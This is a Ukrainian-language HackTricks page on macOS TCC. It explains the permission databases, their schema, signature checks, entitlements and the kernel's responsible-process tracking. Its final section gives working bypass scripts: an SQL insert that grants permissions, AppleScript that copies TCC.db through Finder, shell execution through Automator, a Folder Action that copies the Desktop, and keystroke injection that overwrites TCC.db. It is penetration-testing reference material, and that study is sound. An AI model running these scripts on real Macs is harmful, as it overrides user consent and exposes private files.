# macOS TCC

{{#include ../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="basic-information"></span>**Основна інформація**

**TCC (прозорість, згода та контроль)** — це протокол безпеки, призначений для керування дозволами застосунків. Його головне завдання — захищати доступ до таких чутливих функцій і даних, як **служби геолокації, контакти, фотографії, мікрофон, камера, функції доступності та повний доступ до диска**. Вимагаючи явної згоди користувача, перш ніж надати застосунку доступ до них, TCC посилює конфіденційність і контроль користувачів над власними даними.

Користувачі стикаються з TCC, коли застосунки запитують доступ до захищених функцій. Тоді з’являється запит, у якому можна **надати або відхилити доступ**. Крім того, TCC враховує безпосередні дії користувача, як-от **перетягування файлів у застосунок**, щоб надати доступ до конкретних файлів. Це гарантує, що застосунки отримують доступ лише до того, що було явно дозволено.

![Приклад запиту TCC](https://rainforest.engineering/images/posts/macos-tcc/tcc-prompt.png?1620047855)

За роботу **TCC** відповідає **демон**, розташований у `/System/Library/PrivateFrameworks/TCC.framework/Support/tccd` і налаштований у `/System/Library/LaunchDaemons/com.apple.tccd.system.plist` (де зареєстровано службу Mach `com.apple.tccd.system`).

Для кожного користувача, який увійшов у систему, працює **tccd у режимі користувача**, визначений у `/System/Library/LaunchAgents/com.apple.tccd.plist`. Він реєструє служби Mach `com.apple.tccd` і `com.apple.usernotifications.delegate.com.apple.tccd`.

Тут можна побачити tccd, що працює від імені системи та від імені користувача:

```bash
ps -ef | grep tcc
    0   374     1   0 Thu07PM ??         2:01.66 /System/Library/PrivateFrameworks/TCC.framework/Support/tccd system
  501 63079     1   0  6:59PM ??         0:01.95 /System/Library/PrivateFrameworks/TCC.framework/Support/tccd
```

Дозволи **успадковуються від батьківської** програми, а **їхній облік** **ведеться** на основі **Bundle ID** та **Developer ID**.

### <span class="translation-source-anchor" id="tcc-databases"></span>Бази даних TCC

Надані дозволи та відмови зберігаються в кількох базах даних TCC:

- Загальносистемна база даних у **`/Library/Application Support/com.apple.TCC/TCC.db`** .
  - Ця база даних **захищена SIP**, тому записувати до неї можна лише після обходу SIP.
- Користувацька база даних TCC **`$HOME/Library/Application Support/com.apple.TCC/TCC.db`** для налаштувань окремих користувачів.
  - Ця база даних захищена: записувати до неї можуть лише процеси з високими привілеями TCC, як-от Full Disk Access (але вона не захищена SIP).

> [!WARNING]
> Зазначені вище бази даних також **захищені TCC від читання**. Тому ви **не зможете прочитати** базу даних TCC свого звичайного користувача, якщо не використовуєте процес із відповідними привілеями TCC.
>
> Однак пам’ятайте: процес із такими високими привілеями (як-от **FDA** або **`kTCCServiceEndpointSecurityClient`**) зможе записувати до користувацької бази даних TCC.

- Існує **третя** база даних TCC у **`/var/db/locationd/clients.plist`**, у якій зазначено клієнтів, яким дозволено **доступ до служб геолокації**.
- **`/Library/Application Support/com.apple.TCC/REG.db`** містить записи про зареєстровані шляхи до баз даних TCC. Підставлену користувацьку базу даних може бути відхилено, якщо її не зареєстровано; саме по собі знання цього шляху не надає доступу до жодної з баз даних.<sup>[[6]](#references)</sup>
- **`/Library/Application Support/com.apple.TCC/MDMOverrides.plist`** містить рішення керованої політики Privacy Preferences Policy Control (PPPC). Перевіряйте її, коли програма має дозвіл, наданий через керовану політику, але його немає у звичайних рядках `access`.<sup>[[7]](#references)</sup>
- Захищений SIP файл **`/Library/Apple/Library/Bundles/TCC_Compatibility.bundle/Contents/Resources/AllowApplicationsList.plist`** (який, однак, може читати будь-хто) містить список дозволених програм, яким потрібен виняток TCC.

> [!TIP]
> База даних TCC в **iOS** розташована в **`/private/var/mobile/Library/TCC/TCC.db`**.

> [!TIP]
> **Інтерфейс Центру сповіщень** може **вносити зміни до системної бази даних TCC**:
>
> ```bash
> codesign -dv --entitlements :- /System/Library/PrivateFrameworks/TCC.framework/> Support/tccd
> [..]
> com.apple.private.tcc.manager
> com.apple.rootless.storage.TCC
> ```
>
> Однак користувачі можуть **скидати правила** за допомогою утиліти командного рядка **`tccutil`**; для неї не задокументовано операції запиту.<sup>[[4]](#references)</sup>

#### <span class="translation-source-anchor" id="query-the-databases"></span>Запити до баз даних

{{#tabs}}
{{#tab name="user DB"}}

```bash
sqlite3 ~/Library/Application\ Support/com.apple.TCC/TCC.db
sqlite> .schema
# Tables: admin, policies, active_policy, access, access_overrides, expired, active_policy_id
# The table access contains the permissions per services
sqlite> select service, client, auth_value, auth_reason from access;
kTCCServiceLiverpool|com.apple.syncdefaultsd|2|4
kTCCServiceSystemPolicyDownloadsFolder|com.tinyspeck.slackmacgap|2|2
kTCCServiceMicrophone|us.zoom.xos|2|2
[...]

# Check user approved permissions for telegram
sqlite> select * from access where client LIKE "%telegram%" and auth_value=2;
# Check user denied permissions for telegram
sqlite> select * from access where client LIKE "%telegram%" and auth_value=0;
```

{{#endtab}}

{{#tab name="system DB"}}

```bash
sqlite3 /Library/Application\ Support/com.apple.TCC/TCC.db
sqlite> .schema
# Tables: admin, policies, active_policy, access, access_overrides, expired, active_policy_id
# The table access contains the permissions per services
sqlite> select service, client, auth_value, auth_reason from access;
kTCCServiceLiverpool|com.apple.syncdefaultsd|2|4
kTCCServiceSystemPolicyDownloadsFolder|com.tinyspeck.slackmacgap|2|2
kTCCServiceMicrophone|us.zoom.xos|2|2
[...]

# Get all FDA
sqlite> select service, client, auth_value, auth_reason from access where service = "kTCCServiceSystemPolicyAllFiles" and auth_value=2;

# Check user approved permissions for telegram
sqlite> select * from access where client LIKE "%telegram%" and auth_value=2;
# Check user denied permissions for telegram
sqlite> select * from access where client LIKE "%telegram%" and auth_value=0;
```

{{#endtab}}
{{#endtabs}}

> [!TIP]
> Перевіривши обидві бази даних, можна з’ясувати, які дозволи застосунку надано, у яких відмовлено, а яких він не має (застосунок запитає їх).

- **`service`** — це рядкове представлення **дозволу** TCC
- **`client`** — це **ідентифікатор пакета** або **шлях до виконуваного файлу**, для якого визначено дозволи
- **`client_type`** указує, чи це ідентифікатор пакета (0), чи абсолютний шлях (1)

<details>

<summary>Як виконати, якщо це абсолютний шлях</summary>

Просто виконайте **`launctl load you_bin.plist`**, використовуючи plist такого вигляду:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <!-- Label for the job -->
    <key>Label</key>
    <string>com.example.yourbinary</string>

    <!-- The path to the executable -->
    <key>Program</key>
    <string>/path/to/binary</string>

    <!-- Arguments to pass to the executable (if any) -->
    <key>ProgramArguments</key>
    <array>
        <string>arg1</string>
        <string>arg2</string>
    </array>

    <!-- Run at load -->
    <key>RunAtLoad</key>
    <true/>

    <!-- Keep the job alive, restart if necessary -->
    <key>KeepAlive</key>
    <true/>

    <!-- Standard output and error paths (optional) -->
    <key>StandardOutPath</key>
    <string>/tmp/YourBinary.stdout</string>
    <key>StandardErrorPath</key>
    <string>/tmp/YourBinary.stderr</string>
</dict>
</plist>
```

</details>

- **`auth_value`** може мати різні значення: denied(0), unknown(1), allowed(2) або limited(3).
- **`auth_reason`** може набувати таких значень: Error(1), User Consent(2), User Set(3), System Set(4), Service Policy(5), MDM Policy(6), Override Policy(7), Missing usage string(8), Prompt Timeout(9), Preflight Unknown(10), Entitled(11), App Type Policy(12).
- Поле **csreq** вказує, як перевірити виконуваний файл перед запуском і наданням дозволів TCC:

```bash
# Query to get cserq in printable hex
select service, client, hex(csreq) from access where auth_value=2;

# To decode it (https://stackoverflow.com/questions/52706542/how-to-get-csreq-of-macos-application-on-command-line):
BLOB="FADE0C000000003000000001000000060000000200000012636F6D2E6170706C652E5465726D696E616C000000000003"
echo "$BLOB" | xxd -r -p > terminal-csreq.bin
csreq -r- -t < terminal-csreq.bin

# To create a new one (https://stackoverflow.com/questions/52706542/how-to-get-csreq-of-macos-application-on-command-line):
REQ_STR=$(codesign -d -r- /Applications/Utilities/Terminal.app/ 2>&1 | awk -F ' => ' '/designated/{print $2}')
echo "$REQ_STR" | csreq -r- -b /tmp/csreq.bin
REQ_HEX=$(xxd -p /tmp/csreq.bin  | tr -d '\n')
echo "X'$REQ_HEX'"
```

- Докладніше про **інші поля** таблиці можна дізнатися в [**цьому дописі в блозі**](https://www.rainforestqa.com/blog/macos-tcc-db-deep-dive).<sup>[[1]](#references)</sup>

Ви також можете перевірити **вже надані дозволи** для застосунків у `System Preferences --> Security & Privacy --> Privacy --> Files and Folders`.

> [!TIP]
> Користувачі можуть **скинути** правила за допомогою **`tccutil`**, але для перевірки наданих дозволів потрібно переглянути бази даних.<sup>[[4]](#references)</sup>

#### <span class="translation-source-anchor" id="reset-tcc-permissions"></span>Скидання дозволів TCC

```bash
# You can reset all the permissions given to an application with
tccutil reset All app.some.id

# Reset the permissions granted to all apps
tccutil reset All
```

#### <span class="translation-source-anchor" id="identify-apple-events-sender-and-target-grants"></span>Визначення дозволів для відправників і цілей Apple Events

Дозвіл Automation — це рішення для **конкретної пари відправника й цілі**, а не дозвіл керувати кожним застосунком. Якщо маєте доступ до бази даних користувача, перелічіть дозволені пари відправника й цілі, перш ніж випробовувати наведені нижче сценарії [Apple Events](macos-apple-events.md) або Finder. `csreq` визначає відправника, а `indirect_object_code_identity` — ціль; декодуйте кожен із цих blob, що не є null, методом `csreq`, описаним вище.<sup>[[1]](#references)</sup>

```bash
sqlite3 "$HOME/Library/Application Support/com.apple.TCC/TCC.db" \
  "SELECT client, indirect_object_identifier AS target, \
          hex(csreq) AS sender_req, \
          hex(indirect_object_code_identity) AS target_req \
   FROM access WHERE service='kTCCServiceAppleEvents' AND auth_value=2;"
```

### <span class="translation-source-anchor" id="tcc-signature-checks"></span>Перевірки підпису TCC

**База даних** TCC зберігає **Bundle ID** застосунку, а також **зберігає** **інформацію** про його **підпис**, щоб **переконатися**, що дозвіл запитує саме той застосунок, якому він належить.

```bash
# From sqlite
sqlite> select service, client, hex(csreq) from access where auth_value=2;
#Get csreq

# From bash
echo FADE0C00000000CC000000010000000600000007000000060000000F0000000E000000000000000A2A864886F763640601090000000000000000000600000006000000060000000F0000000E000000010000000A2A864886F763640602060000000000000000000E000000000000000A2A864886F7636406010D0000000000000000000B000000000000000A7375626A6563742E4F550000000000010000000A364E33385657533542580000000000020000001572752E6B656570636F6465722E54656C656772616D000000 | xxd -r -p - > /tmp/telegram_csreq.bin
## Get signature checks
csreq -t -r /tmp/telegram_csreq.bin
(anchor apple generic and certificate leaf[field.1.2.840.113635.100.6.1.9] /* exists */ or anchor apple generic and certificate 1[field.1.2.840.113635.100.6.2.6] /* exists */ and certificate leaf[field.1.2.840.113635.100.6.1.13] /* exists */ and certificate leaf[subject.OU] = "6N38VWS5BX") and identifier "ru.keepcoder.Telegram"
```

> [!WARNING]
> Отже, інші програми з такою самою назвою та ідентифікатором пакета не зможуть користуватися дозволами, наданими іншим програмам.

### <span class="translation-source-anchor" id="entitlements--tcc-permissions"></span>Права доступу та дозволи TCC

Дозвіл TCC не скасовує обмежень **App Sandbox**. Клієнту камери, що працює в пісочниці, потрібне `com.apple.security.device.camera`; Apple також надає цю можливість програмам із Hardened Runtime. Жодне з цих прав доступу не обходить окремий запит на згоду користувача. Не вважайте право доступу для пісочниці безумовною передумовою для кожного процесу, що працює поза пісочницею. Якщо запит не вдається, перевірте як права доступу виконуваного файлу, так і програму, відповідальну за запит.<sup>[[8]](#references)[[9]](#references)</sup>

Зверніть увагу, що права доступу зберігаються у файлах plist і є частиною підпису коду. У підписі коду їхні хеші додатково зберігаються у спеціальних слотах; перевіряти ці права може як код ядра в ядрі, так і код користувацького режиму за допомогою `csops(#169)` або `csops_audittoken(#170)`.

Однак для **доступу** програм до **певних папок користувача**, як-от `~/Desktop`, `~/Downloads` і `~/Documents`, їм **не потрібно** мати жодних спеціальних **прав доступу.** Система непомітно керуватиме доступом і за потреби **запитуватиме дозвіл користувача**.

- [https://newosxbook.com/ent.php](https://newosxbook.com/ent.php)

Програми Apple **не показуватимуть запитів**. Вони містять **заздалегідь надані права** у своєму списку **прав доступу**. Це означає, що вони **ніколи не показуватимуть спливних вікон** **і не** з’являтимуться в жодній із **баз даних TCC.** Наприклад:

```bash
codesign -dv --entitlements :- /System/Applications/Calendar.app
[...]
<key>com.apple.private.tcc.allow</key>
<array>
    <string>kTCCServiceReminders</string>
    <string>kTCCServiceCalendar</string>
    <string>kTCCServiceAddressBook</string>
</array>
```

Це дасть змогу уникнути запиту Calendar до користувача на доступ до нагадувань, календаря та адресної книги.

> [!TIP]
> Окрім офіційної документації щодо прав доступу, також можна знайти неофіційну **цікаву інформацію про права доступу на** [**https://newosxbook.com/ent.jl**](https://newosxbook.com/ent.jl)

Ось деякі дозволи TCC: kTCCServiceAppleEvents, kTCCServiceCalendar, kTCCServicePhotos... Загальнодоступного списку, який визначає всі ці дозволи, немає, але можна переглянути цей [**список відомих дозволів**](https://www.rainforestqa.com/blog/macos-tcc-db-deep-dive#service).<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="sensitive-unprotected-places"></span>Чутливі місця без захисту

- $HOME (сам каталог)
- $HOME/.ssh, $HOME/.aws тощо
- /tmp

### <span class="translation-source-anchor" id="user-intent--comapplemacl"></span>Намір користувача / com.apple.macl

Як зазначалося раніше, можна **надати застосунку доступ до файлу, перетягнувши\&скинувши файл у нього**. Цей доступ не буде зазначено в жодній базі даних TCC, але його буде збережено як **розширений** **атрибут файлу**. Цей атрибут **зберігатиме UUID** застосунку, якому надано доступ:<sup>[[2]](#references)</sup>

```bash
xattr Desktop/private.txt
com.apple.macl

# Check extra access to the file
## Script from https://gist.githubusercontent.com/brunerd/8bbf9ba66b2a7787e1a6658816f3ad3b/raw/34cabe2751fb487dc7c3de544d1eb4be04701ac5/maclTrack.command
macl_read Desktop/private.txt
Filename,Header,App UUID
"Desktop/private.txt",0300,769FD8F1-90E0-3206-808C-A8947BEBD6C3

# Get the UUID of the app
otool -l /System/Applications/Utilities/Terminal.app/Contents/MacOS/Terminal| grep uuid
    uuid 769FD8F1-90E0-3206-808C-A8947BEBD6C3
```

> [!TIP]
> Цікаво, що атрибут **`com.apple.macl`** контролює **Sandbox**, а не tccd.
>
> Також зауважте: якщо перенести файл, який надає доступ до UUID застосунку на вашому комп’ютері, на інший комп’ютер, він не надасть доступу до цього застосунку, оскільки на іншому комп’ютері той самий застосунок матиме інший UID.

Розширений атрибут `com.apple.macl` **не можна видалити** так само, як інші розширені атрибути, оскільки він **захищений SIP**. Однак, як [**пояснено в цій публікації**](https://www.brunerd.com/blog/2020/01/07/track-and-tackle-com-apple-macl/), його можна прибрати: **заархівувати** файл, **видалити** його та **розархівувати**.<sup>[[3]](#references)</sup>






## <span class="translation-source-anchor" id="xnu-responsible-process-mechanism"></span>Механізм відповідального процесу в XNU

У macOS/iOS механізм **відповідального процесу** — важливий засіб безпеки, який використовують **TCC (Transparency, Consent, and Control)** та інші системи безпеки, щоб визначати, який процес зрештою відповідає за дію, навіть якщо вона виконується через ланцюжок дочірніх процесів.

Коли TCC перевіряє дозволи (наприклад, на доступ до камери, мікрофона чи геолокації), він не завжди перевіряє безпосередньо процес, який надсилає запит. Натомість він перевіряє **відповідальний процес** — зазвичай GUI-застосунок, який ініціював дію, навіть якщо сам запит надходить від допоміжного процесу або демона.

Щоб визначити застосунок, якому фактично приписується запит, відстежуйте повідомлення TCC `AttributionChain` під час виконання захищеної операції. Це надійніше, ніж надавати дозвіл допоміжному виконуваному файлу лише тому, що саме він викликав API. Порівняйте вказану в повідомленнях ідентичність з ідентифікатором пакета або шляхом і вимогою до підпису у відповідному рядку `access`  .<sup>[[10]](#references)</sup>

```bash
log stream --debug --predicate 'subsystem == "com.apple.TCC" AND eventMessage BEGINSWITH "AttributionChain"'
```

<details>
<summary>Як визначається відповідальний процес</summary>

### <span class="translation-source-anchor" id="process-structure-fields"></span>Поля структури процесу

Кожен процес у XNU зберігає два ключові ідентифікатори UUID:

```c
// From bsd/sys/proc_internal.h
struct proc {
    // ...
    pid_t   p_responsible_pid;          // PID of the responsible process
    uint8_t p_uuid[16];                 // UUID from LC_UUID load command (self)
    uint8_t p_responsible_uuid[16];     // UUID of pid responsible for this process
    // ...
};
```

- **`p_uuid`**: Власний UUID процесу (з команди завантаження `LC_UUID` його бінарного файлу Mach-O)
- **`p_responsible_pid`**: PID відповідального процесу
- **`p_responsible_uuid`**: UUID відповідального процесу (зберігається навіть після завершення цього процесу)

### <span class="translation-source-anchor" id="how-responsible-process-is-set"></span>Як визначається відповідальний процес

1. **Під час створення процесу (Fork)**

Коли новий процес створюється через `fork()` або `posix_spawn()`, відповідальний процес успадковується від батьківського процесу (системний виклик `exec()` повторно використовує наявну структуру `proc`, тому цей крок там не повторюється):

**Розташування**: `bsd/kern/kern_fork.c:1053`

```c
// In fork1_internal() - called during all process creation
proc_set_responsible_pid(child_proc, parent_proc->p_responsible_pid);
```

**Ключові моменти:**
- Дочірні процеси **успадковують** `p_responsible_pid` батьківського процесу
- Це створює **ланцюг відповідальності** в ієрархії процесів
- Відповідальний процес зазвичай вказує на початкову GUI-програму

2. **Основна функція: `proc_set_responsible_pid()`**

**Розташування**: `bsd/kern/kern_proc.c:4817-4831`

```c
void
proc_set_responsible_pid(proc_t target_proc, pid_t responsible_pid)
{
    target_proc->p_responsible_pid = responsible_pid;
    
    if (responsible_pid >= 0) {
        proc_t responsible_proc = proc_find(responsible_pid);
        if (responsible_proc != PROC_NULL) {
            // Copy the responsible process's UUID for persistent identification
            proc_getexecutableuuid(responsible_proc, 
                target_proc->p_responsible_uuid, 
                sizeof(target_proc->p_responsible_uuid));
            proc_rele(responsible_proc);
        }
    }
    return;
}
```

**Що робить ця функція:**
1. **Задає PID відповідального процесу** в цільовому процесі
2. **Знаходить відповідальний процес** за допомогою `proc_find()` (збільшує лічильник посилань)
3. **Копіює UUID** з `p_uuid` відповідального процесу до `p_responsible_uuid` цільового процесу
4. **Звільняє посилання** за допомогою `proc_rele()` (зменшує лічильник посилань)

3. **Навіщо зберігати і PID, і UUID?**

Підхід зі зберіганням обох значень розв’язує важливу проблему:

| Поле | Призначення | Проблема | Рішення |
|-------|---------|---------|----------|
| `p_responsible_pid` | Швидкий пошук поточного процесу | PID може бути використаний повторно після завершення процесу | Використовується для пошуку активного процесу |
| `p_responsible_uuid` | Постійна ідентифікація | Зберігається після завершення процесу | Використовується для перевірок безпеки та аудиту |

**Проблема**: Якщо відповідальний процес завершиться раніше за дочірній, його PID може бути повторно використаний і призначений зовсім іншому процесу.

**Рішення**: UUID є незмінним і однозначно ідентифікує конкретний бінарний файл, який був відповідальним, навіть після завершення його процесу.

### <span class="translation-source-anchor" id="process-creation-flow"></span>Послідовність створення процесу

```
┌─────────────────────────────────────────────────────────────┐
│ Parent Process (e.g., Safari)                               │
│ p_uuid: A155B8BB-7F2C-3EBA-AE7D-60A1F2CDEF81              │
│ p_responsible_pid: 1234 (points to itself)                 │
│ p_responsible_uuid: A155B8BB-7F2C-3EBA-AE7D-60A1F2CDEF81  │
└─────────────────────┬───────────────────────────────────────┘
                      │
                      │ fork() / posix_spawn()
                      ▼
         ┌────────────────────────────┐
         │ kern_fork.c:fork1_internal │
         │                            │
         │ proc_set_responsible_pid(  │
         │   child_proc,              │
         │   parent->p_responsible_pid│
         │ );                         │
         └────────────┬───────────────┘
                      │
                      ▼
         ┌────────────────────────────┐
         │ proc_set_responsible_pid() │
         │                            │
         │ 1. Set p_responsible_pid   │
         │ 2. Find responsible proc   │
         │ 3. Copy UUID               │
         │ 4. Release reference       │
         └────────────┬───────────────┘
                      │
                      ▼
┌─────────────────────────────────────────────────────────────┐
│ Child Process (e.g., SafariHelper)                          │
│ p_uuid: B266C9DD-8E3F-4AAA-9F1E-71D2E3CDEF82              │
│ p_responsible_pid: 1234 (inherited from parent)            │
│ p_responsible_uuid: A155B8BB-7F2C-3EBA-AE7D-60A1F2CDEF81  │
│                     (copied from Safari)                    │
└─────────────────────────────────────────────────────────────┘
```

### <span class="translation-source-anchor" id="uuid-source-lc_uuid-load-command"></span>Джерело UUID: команда завантаження LC_UUID

UUID, збережений у `p_uuid`, походить із **команди завантаження `LC_UUID` виконуваного файлу Mach-O**:

1. **Час компіляції**

```bash
# When linking, the linker (ld) generates a unique UUID
$ ld -o myapp myapp.o
# Embedded in the Mach-O binary as LC_UUID load command
```

2. **Час виконання**

**Розташування**: `bsd/kern/mach_loader.c:2393-2413`

```c
static load_return_t
load_uuid(struct uuid_command *uulp, char *command_end, load_result_t *result)
{
    if ((uulp->cmdsize < sizeof(struct uuid_command)) ||
        (((char *)uulp + sizeof(struct uuid_command)) > command_end)) {
        return LOAD_BADMACHO;
    }

    // Extract UUID from LC_UUID load command
    memcpy(&result->uuid[0], &uulp->uuid[0], sizeof(result->uuid));
    return LOAD_SUCCESS;
}
```

3. **Зберігається в структурі процесу**

**Розташування**: `bsd/kern/kern_exec.c:2281`

```c
// After loading the Mach-O binary during exec()
proc_setexecutableuuid(p, &load_result.uuid[0]);
```

**Розташування**: `bsd/kern/kern_proc.c:1912-1915`

```c
void
proc_setexecutableuuid(proc_t p, const unsigned char *uuid)
{
    memcpy(p->p_uuid, uuid, sizeof(p->p_uuid));
}
```
</details>


## <span class="translation-source-anchor" id="tcc-privesc--bypasses"></span>Підвищення привілеїв і обходи TCC

### <span class="translation-source-anchor" id="insert-into-tcc"></span>Додавання запису до TCC

Якщо на певному етапі ви отримаєте доступ на запис до бази даних TCC, можете скористатися чимось на зразок наведеного нижче, щоб додати запис (видаліть коментарі):

<details>

<summary>Приклад додавання запису до TCC</summary>

```sql
INSERT INTO access (
    service,
    client,
    client_type,
    auth_value,
    auth_reason,
    auth_version,
    csreq,
    policy_id,
    indirect_object_identifier_type,
    indirect_object_identifier,
    indirect_object_code_identity,
    flags,
    last_modified,
    pid,
    pid_version,
    boot_uuid,
    last_reminded
) VALUES (
    'kTCCServiceSystemPolicyDesktopFolder', -- service
    'com.googlecode.iterm2', -- client
    0, -- client_type (0 - bundle id)
    2, -- auth_value  (2 - allowed)
    3, -- auth_reason (3 - "User Set")
    1, -- auth_version (always 1)
    X'FADE0C00000000C40000000100000006000000060000000F0000000200000015636F6D2E676F6F676C65636F64652E697465726D32000000000000070000000E000000000000000A2A864886F7636406010900000000000000000006000000060000000E000000010000000A2A864886F763640602060000000000000000000E000000000000000A2A864886F7636406010D0000000000000000000B000000000000000A7375626A6563742E4F550000000000010000000A483756375859565137440000', -- csreq is a BLOB, set to NULL for now
    NULL, -- policy_id
    NULL, -- indirect_object_identifier_type
    'UNUSED', -- indirect_object_identifier - default value
    NULL, -- indirect_object_code_identity
    0, -- flags
    strftime('%s', 'now'), -- last_modified with default current timestamp
    NULL, -- assuming pid is an integer and optional
    NULL, -- assuming pid_version is an integer and optional
    'UNUSED', -- default value for boot_uuid
    strftime('%s', 'now') -- last_reminded with default current timestamp
);
```

</details>

### <span class="translation-source-anchor" id="tcc-payloads"></span>Пейлоади TCC

Якщо вам вдалося отримати доступ до застосунку з певними дозволами TCC, перегляньте наведену нижче сторінку з пейлоадами TCC, щоб скористатися цими дозволами:


{{#ref}}
macos-tcc-payloads.md
{{#endref}}

### Apple Events

Дізнайтеся про Apple Events тут:


{{#ref}}
macos-apple-events.md
{{#endref}}

### <span class="translation-source-anchor" id="automation-finder-to-fda"></span>Автоматизація (Finder) для FDA\*

Назва дозволу «Автоматизація» в TCC: **`kTCCServiceAppleEvents`**\
Цей конкретний дозвіл TCC також указує в базі даних TCC **застосунок, яким можна керувати** (тобто дозвіл не дає змоги керувати всім без винятку).

**Finder** — це застосунок, який **завжди має FDA** (навіть якщо це не відображається в інтерфейсі), тому, якщо у вас є права **автоматизації** щодо нього, ви можете скористатися його привілеями, щоб **змусити його виконати певні дії**.\
У цьому випадку вашому застосунку потрібен дозвіл **`kTCCServiceAppleEvents`** щодо **`com.apple.Finder`**.<sup>[[4]](#references)</sup>

{{#tabs}}
{{#tab name="Steal users TCC.db"}}

```applescript
# This AppleScript will copy the system TCC database into /tmp
osascript<<EOD
tell application "Finder"
    set homeFolder to path to home folder as string
    set sourceFile to (homeFolder & "Library:Application Support:com.apple.TCC:TCC.db") as alias
    set targetFolder to POSIX file "/tmp" as alias
    duplicate file sourceFile to targetFolder with replacing
end tell
EOD
```

{{#endtab}}

{{#tab name="Steal systems TCC.db"}}

```applescript
osascript<<EOD
tell application "Finder"
    set sourceFile to POSIX file "/Library/Application Support/com.apple.TCC/TCC.db" as alias
    set targetFolder to POSIX file "/tmp" as alias
    duplicate file sourceFile to targetFolder with replacing
end tell
EOD
```

{{#endtab}}
{{#endtabs}}

Один з описаних варіантів запису, коли доступний шлях Automation до Finder, полягає в тому, щоб змусити Finder **перейменувати каталог користувача `com.apple.TCC`**. Потім базу даних за перейменованим шляхом копіювали до тимчасового каталогу, змінювали там, копіювали назад і відновлювали назву каталогу. Новий рядок `kTCCServiceAppleEvents` має ідентифікувати **і** бінарний файл-відправник, і Finder, включно з їхніми вимогами до коду; надати дозвіл відправнику без ідентифікації цільової програми — не те саме. Цей метод залежить від шляху, тому перевіряйте його на цільовій версії macOS, а не припускайте, що одного лише доступу до Finder через Automation достатньо для довільного запису в базу даних.<sup>[[11]](#references)</sup>

> [!WARNING]
> Маючи цей дозвіл, ви зможете **попросити Finder отримати доступ до папок з обмеженнями TCC** і передати вам файли, але, наскільки мені відомо, ви **не зможете змусити Finder виконати довільний код**, щоб повною мірою скористатися його доступом FDA.
>
> Отже, ви не зможете скористатися всіма можливостями FDA.

Це запит TCC на отримання привілеїв Automation для керування Finder:

<figure><img src="../../../../images/image (27).png" alt="" width="244"><figcaption></figcaption></figure>

> [!CAUTION]
> Зверніть увагу: оскільки застосунок **Automator** має дозвіл TCC **`kTCCServiceAppleEvents`**, він може **керувати будь-яким застосунком**, зокрема Finder. Тож, маючи дозвіл на керування Automator, ви також зможете керувати **Finder** за допомогою коду, подібного до наведеного нижче:

<details>

<summary>Отримати оболонку в Automator</summary>

```applescript
osascript<<EOD
set theScript to "touch /tmp/something"

tell application "Automator"
   set actionID to Automator action id "com.apple.RunShellScript"
   tell (make new workflow)
      add actionID to it
      tell last Automator action
         set value of setting "inputMethod" to 1
         set value of setting "COMMAND_STRING" to theScript
      end tell
      execute it
   end tell
   activate
end tell
EOD
# Once inside the shell you can use the previous code to make Finder copy the TCC databases for example and not TCC prompt will appear
```

</details>

Те саме відбувається з **програмою Script Editor:** вона може керувати Finder, але за допомогою AppleScript ви не можете змусити її виконати скрипт.

### <span class="translation-source-anchor" id="automation-se-to-some-tcc"></span>Автоматизація (SE) для доступу до деяких ресурсів TCC

**System Events може створювати Folder Actions, а Folder Actions можуть отримувати доступ до деяких папок TCC** (Desktop, Documents & Downloads), тому для зловживання цією поведінкою можна використати скрипт на кшталт наведеного нижче:

```bash
# Create script to execute with the action
cat > "/tmp/script.js" <<EOD
var app = Application.currentApplication();
app.includeStandardAdditions = true;
app.doShellScript("cp -r $HOME/Desktop /tmp/desktop");
EOD

osacompile -l JavaScript -o "$HOME/Library/Scripts/Folder Action Scripts/script.scpt" "/tmp/script.js"

# Create folder action with System Events in "$HOME/Desktop"
osascript <<EOD
tell application "System Events"
    -- Ensure Folder Actions are enabled
    set folder actions enabled to true

    -- Define the path to the folder and the script
    set homeFolder to path to home folder as text
    set folderPath to homeFolder & "Desktop"
    set scriptPath to homeFolder & "Library:Scripts:Folder Action Scripts:script.scpt"

    -- Create or get the Folder Action for the Desktop
    if not (exists folder action folderPath) then
        make new folder action at end of folder actions with properties {name:folderPath, path:folderPath}
    end if
    set myFolderAction to folder action folderPath

    -- Attach the script to the Folder Action
    if not (exists script scriptPath of myFolderAction) then
        make new script at end of scripts of myFolderAction with properties {name:scriptPath, path:scriptPath}
    end if

    -- Enable the Folder Action and the script
    enable myFolderAction
end tell
EOD

# File operations in the folder should trigger the Folder Action
touch "$HOME/Desktop/file"
rm "$HOME/Desktop/file"
```

### <span class="translation-source-anchor" id="automation-se--accessibility-to-fda"></span>Автоматизація (SE) + доступність для FDA

Автоматизація через **`System Events`** + доступність (за допомогою `kTCCServicePostEvent` і `kTCCServiceAccessibility`) дає змогу **надсилати натискання клавіш процесам**. У такий спосіб можна використати Finder, щоб змінити TCC.db користувача або надати довільному застосунку FDA (хоча для цього може знадобитися ввести пароль).

Приклад перезапису TCC.db користувача через Finder:

```applescript
-- store the TCC.db file to copy in /tmp
osascript <<EOF
tell application "System Events"
    -- Open Finder
    tell application "Finder" to activate

    -- Open the /tmp directory
    keystroke "g" using {command down, shift down}
    delay 1
    keystroke "/tmp"
    delay 1
    keystroke return
    delay 1

    -- Select and copy the file
    keystroke "TCC.db"
    delay 1
    keystroke "c" using {command down}
    delay 1

    -- Resolve $HOME environment variable
    set homePath to system attribute "HOME"

    -- Navigate to the Desktop directory under $HOME
    keystroke "g" using {command down, shift down}
    delay 1
    keystroke homePath & "/Library/Application Support/com.apple.TCC"
    delay 1
    keystroke return
    delay 1

    -- Check if the file exists in the destination and delete if it does (need to send keystorke code: https://macbiblioblog.blogspot.com/2014/12/key-codes-for-function-and-special-keys.html)
    keystroke "TCC.db"
    delay 1
    keystroke return
    delay 1
    key code 51 using {command down}
    delay 1

    -- Paste the file
    keystroke "v" using {command down}
end tell
EOF
```

### <span class="translation-source-anchor" id="ktccserviceaccessibility-to-fda"></span>`kTCCServiceAccessibility` до FDA\*

Перегляньте цю сторінку, щоб знайти [**payloads для зловживання дозволами Accessibility**](macos-tcc-payloads.md#accessibility) для підвищення привілеїв до FDA\* або, наприклад, запуску кейлогера.

### <span class="translation-source-anchor" id="endpoint-security-client-to-fda"></span>**Endpoint Security Client до FDA**

Якщо у вас є **`kTCCServiceEndpointSecurityClient`**, у вас є FDA. Крапка.

